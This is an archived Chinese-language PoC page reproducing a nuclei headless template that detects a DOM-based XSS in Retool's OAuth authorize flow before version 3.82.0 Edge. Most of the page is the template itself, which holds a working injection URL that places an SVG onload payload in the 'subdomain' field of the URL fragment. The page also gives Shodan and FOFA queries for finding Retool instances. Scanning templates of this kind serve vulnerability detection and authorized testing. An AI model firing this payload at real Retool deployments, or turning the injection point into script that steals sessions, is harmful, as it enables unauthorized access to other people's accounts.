---
title: 'retool-dom-xss: Retool <3.82.0 Edge OAuth Authorize - DOM Based XSS'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Retool
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/headless/vulnerabilities/retool/retool-dom-xss.yaml
biupoc_url: https://poc.biu.life/ti/6sXNjYVvu0GC0oEj-d59eoqIcWcQFhtHxWJstr0LqmxzXUpTndk6YqffFoSO3cYzDEv_b7txWzG272UCP0x9bbRX_wprSYHSDDlu-wSAmLHke050Dw
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.retool.com/releases/edge/all
- https://docs.retool.com/changelog/disclosures/custom-component-xss
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/dom-xss.yaml
---

# retool-dom-xss: Retool <3.82.0 Edge OAuth Authorize - DOM Based XSS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6sXNjYVvu0GC0oEj-d59eoqIcWcQFhtHxWJstr0LqmxzXUpTndk6YqffFoSO3cYzDEv_b7txWzG272UCP0x9bbRX_wprSYHSDDlu-wSAmLHke050Dw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Retool
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Retool versions less than 3.82.0-Edge are vulnerable to a DOM-based XSS vulnerability in the OAuth authorization flow.

## PoC

```yaml
id: retool-dom-xss

info:
  name: Retool <3.82.0 Edge OAuth Authorize - DOM Based XSS
  author: rootxharsh,iamnoooob,pdresearch
  severity: high
  description: |
    Retool versions less than 3.82.0-Edge are vulnerable to a DOM-based XSS vulnerability in the OAuth authorization flow.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Retool"
    fofa-query: body="Retool"
  tags: headless,retool,dom,xss,vuln

variables:
  random_int: '{{rand_int(1,1000)}}'

headless:
  - steps:
      - args:
          url: '{{BaseURL}}/oauth/authorize#%7B%20"redirectUri":%20"zzz",%20"resourceId":%20"fff",%20"resourceName":%20"aa",%20"resourceType":%20"azz",%20"userEmail":%20"aaa@aa.com",%20"userFirstName":%20"zzz",%20"userLastName":%20"zzff",%20"xsrfToken":%20"x","subdomain":"aaa<svg/onload=prompt({{random_int}})>aaaa","accessToken":"ab"%20%7D'
        action: navigate

      - action: waitdialog
        name: subdomain_object_dom

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - subdomain_object_dom == true
          - subdomain_object_dom_message == random_int
        condition: and
# digest: 4a0a004730450220375cc5585e3a9a5a81cad09966c0340935d0c7602b3dc821d10960552208dbcb022100fdfbb3666b81360848d2d9636e59a2d6135be7fe0e941b74dccd0d1e3ee77cdd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_retool-dom-xss-retool-3-82-0-edge-oauth-authorize-dom-based-xss.yaml`](../../pocs/2025/2025_retool-dom-xss-retool-3-82-0-edge-oauth-authorize-dom-based-xss.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/headless/vulnerabilities/retool/retool-dom-xss.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.retool.com/releases/edge/all
- https://docs.retool.com/changelog/disclosures/custom-component-xss
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/dom-xss.yaml
